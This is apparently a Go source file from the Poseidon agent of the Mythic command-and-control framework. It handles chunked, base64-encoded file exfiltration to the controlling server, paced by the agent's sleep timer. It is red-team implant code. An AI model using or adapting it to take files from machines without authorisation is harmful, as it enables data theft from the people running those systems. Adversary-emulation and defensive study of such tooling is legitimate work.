package files

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"math"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/profiles"
	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/utils"
	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/utils/structs"
)

const maxUnknownFileSize = 10 * FILE_CHUNK_SIZE // Bound buffered reads from pseudo-files and device streams

var SendToMythicChannel = make(chan structs.SendFileToMythicStruct, 10)

func readUnknownSizeFile(file io.ReadSeeker) ([]byte, error) {
	if _, err := file.Seek(0, io.SeekStart); err != nil {
		return nil, err
	}
	data, err := io.ReadAll(io.LimitReader(file, int64(maxUnknownFileSize)+1))
	if err != nil {
		return nil, err
	}
	if len(data) > maxUnknownFileSize {
		return nil, fmt.Errorf("file exceeds the %d-byte limit for files with an unknown size", maxUnknownFileSize)
	}
	return data, nil
}

// listenForSendFileToMythicMessages reads from SendToMythicChannel to send file transfer messages to Mythic
func listenForSendFileToMythicMessages() {
	for {
		select {
		case fileToMythic := <-SendToMythicChannel:
			fileToMythic.TrackingUUID = utils.GenerateSessionID()
			fileToMythic.FileTransferResponse = make(chan json.RawMessage)
			fileToMythic.Task.Job.FileTransfers[fileToMythic.TrackingUUID] = fileToMythic.FileTransferResponse
			go sendFileMessagesToMythic(fileToMythic)
		}
	}
}

// sendFileToMythic constructs a file transfer message to send to Mythic
func sendFileMessagesToMythic(sendFileToMythic structs.SendFileToMythicStruct) {
	fileID := ""
	finish := func(transferError string) {
		if sendFileToMythic.ResultChannel != nil {
			sendFileToMythic.ResultChannel <- structs.FileTransferResult{FileID: fileID, Error: transferError}
		}
		if sendFileToMythic.FinishedTransfer != nil {
			sendFileToMythic.FinishedTransfer <- 1
		}
	}
	reportError := func(response structs.Response) {
		if sendFileToMythic.ResultChannel == nil {
			sendFileToMythic.Task.Job.SendResponses <- response
		}
		finish(response.UserOutput)
	}
	var size int64
	if sendFileToMythic.Data == nil {
		if sendFileToMythic.File == nil {
			errResponse := sendFileToMythic.Task.NewResponse()
			errResponse.UserOutput = fmt.Sprintf("No data and no file specified when trying to send a file")
			reportError(errResponse)
			return
		}
		fi, err := sendFileToMythic.File.Stat()
		if err != nil {
			errResponse := structs.Response{}
			errResponse.Completed = true
			errResponse.TaskID = sendFileToMythic.Task.TaskID
			errResponse.UserOutput = fmt.Sprintf("Error getting file size: %s", err.Error())
			reportError(errResponse)
			return
		}
		size = fi.Size()
		if size == 0 {
			data, err := readUnknownSizeFile(sendFileToMythic.File)
			if err != nil {
				errResponse := sendFileToMythic.Task.NewResponse()
				errResponse.SetError(fmt.Sprintf("Error reading file with unknown size: %s", err.Error()))
				sendFileToMythic.Task.Job.SendResponses <- errResponse
				sendFileToMythic.FinishedTransfer <- 1
				return
			}
			sendFileToMythic.Data = &data
			size = int64(len(data))
		}
	} else {
		size = int64(len(*sendFileToMythic.Data))
	}

	chunks := uint64(math.Ceil(float64(size) / FILE_CHUNK_SIZE))
	totalChunks := int(chunks)
	fileDownloadData := structs.FileDownloadMessage{}
	fileDownloadData.TotalChunks = totalChunks
	fileDownloadData.FullPath = sendFileToMythic.FullPath
	if sendFileToMythic.FullPath != "" {
		abspath, err := filepath.Abs(sendFileToMythic.FullPath)
		if err != nil {
			errResponse := sendFileToMythic.Task.NewResponse()
			errResponse.SetError(fmt.Sprintf("Error getting full path to file: %s", err.Error()))
			reportError(errResponse)
			return
		}
		fileDownloadData.FullPath = abspath
	}
	fileDownloadData.IsScreenshot = sendFileToMythic.IsScreenshot
	fileDownloadData.FileName = sendFileToMythic.FileName
	// create our normal response message and add our Download part to it
	fileDownloadMsg := structs.Response{}
	fileDownloadMsg.TaskID = sendFileToMythic.Task.TaskID
	fileDownloadMsg.Download = &fileDownloadData
	fileDownloadMsg.TrackingUUID = sendFileToMythic.TrackingUUID
	// send the initial message to Mythic to announce we have a file to transfer
	sendFileToMythic.Task.Job.SendResponses <- fileDownloadMsg

	var fileDetails map[string]interface{}

	for {
		// Wait for a response from the channel
		resp := <-sendFileToMythic.FileTransferResponse
		err := json.Unmarshal(resp, &fileDetails)
		//fmt.Printf("Got %v back from file download first response", fileDetails)
		if err != nil {
			errResponse := sendFileToMythic.Task.NewResponse()
			errResponse.SetError(fmt.Sprintf("Error unmarshaling task response: %s", err.Error()))
			reportError(errResponse)
			return
		}

		//log.Printf("Receive file download registration response %s\n", resp)
		if _, ok := fileDetails["file_id"]; ok {
			fileID = fmt.Sprintf("%v", fileDetails["file_id"])
			updateUserOutput := structs.Response{}
			updateUserOutput.TaskID = sendFileToMythic.Task.TaskID
			updateUserOutput.Status = fmt.Sprintf("Downloading 1/%d Chunks...", totalChunks)
			updateUserOutput.UserOutput = "{\"file_id\": \"" + fmt.Sprintf("%v", fileDetails["file_id"]) + "\", \"total_chunks\": \"" + strconv.Itoa(int(chunks)) + "\"}\n"
			sendFileToMythic.Task.Job.SendResponses <- updateUserOutput
			break
		}
	}
	var r *bytes.Buffer = nil
	if sendFileToMythic.Data != nil {
		r = bytes.NewBuffer(*sendFileToMythic.Data)
	} else {
		sendFileToMythic.File.Seek(0, 0)
	}
	for i := uint64(0); i < chunks; {
		if sendFileToMythic.Task.ShouldStop() {
			// tasked to stop, so bail
			finish("task stopped during file transfer")
			return
		}
		time.Sleep(time.Duration(profiles.GetSleepTime()) * time.Second)
		partSize := int(math.Min(FILE_CHUNK_SIZE, float64(int64(size)-int64(i*FILE_CHUNK_SIZE))))
		partBuffer := make([]byte, partSize)
		// Create a temporary buffer and read a chunk into that buffer from the file
		if sendFileToMythic.Data != nil {
			_, err := r.Read(partBuffer)
			if err != io.EOF && err != nil {
				errResponse := sendFileToMythic.Task.NewResponse()
				errResponse.SetError(fmt.Sprintf("\nError reading from file: %s\n", err.Error()))
				reportError(errResponse)
				return
			}
		} else {
			// Skipping i*FILE_CHUNK_SIZE bytes from the begging of the file, os.SeekStart, 0
			sendFileToMythic.File.Seek(int64(i*FILE_CHUNK_SIZE), 0)
			_, err := sendFileToMythic.File.Read(partBuffer)
			if err != io.EOF && err != nil {
				errResponse := sendFileToMythic.Task.NewResponse()
				errResponse.SetError(fmt.Sprintf("\nError reading from file: %s\n", err.Error()))
				reportError(errResponse)
				return
			}
		}

		fileDownloadData = structs.FileDownloadMessage{}
		fileDownloadData.ChunkNum = int(i) + 1
		fileDownloadData.FileID = fileDetails["file_id"].(string)
		fileDownloadData.ChunkData = base64.StdEncoding.EncodeToString(partBuffer)
		fileDownloadMsg.Download = &fileDownloadData
		fileDownloadMsg.Status = fmt.Sprintf("Downloading %d/%d Chunks...", fileDownloadData.ChunkNum, totalChunks)
		sendFileToMythic.Task.Job.SendResponses <- fileDownloadMsg

		// Wait for a response for our file chunk
		var postResp map[string]interface{}
		for {
			decResp := <-sendFileToMythic.FileTransferResponse
			err := json.Unmarshal(decResp, &postResp) // Wait for a response for our file chunk

			if err != nil {
				errResponse := sendFileToMythic.Task.NewResponse()
				errResponse.Completed = true
				errResponse.UserOutput = fmt.Sprintf("Error unmarshaling task response: %s", err.Error())
				reportError(errResponse)
				return
			}

			if strings.Contains(postResp["status"].(string), "success") {
				// only go to the next chunk if this one was successful
				i++
				break
			}
		}
	}
	finish("")
	return
}
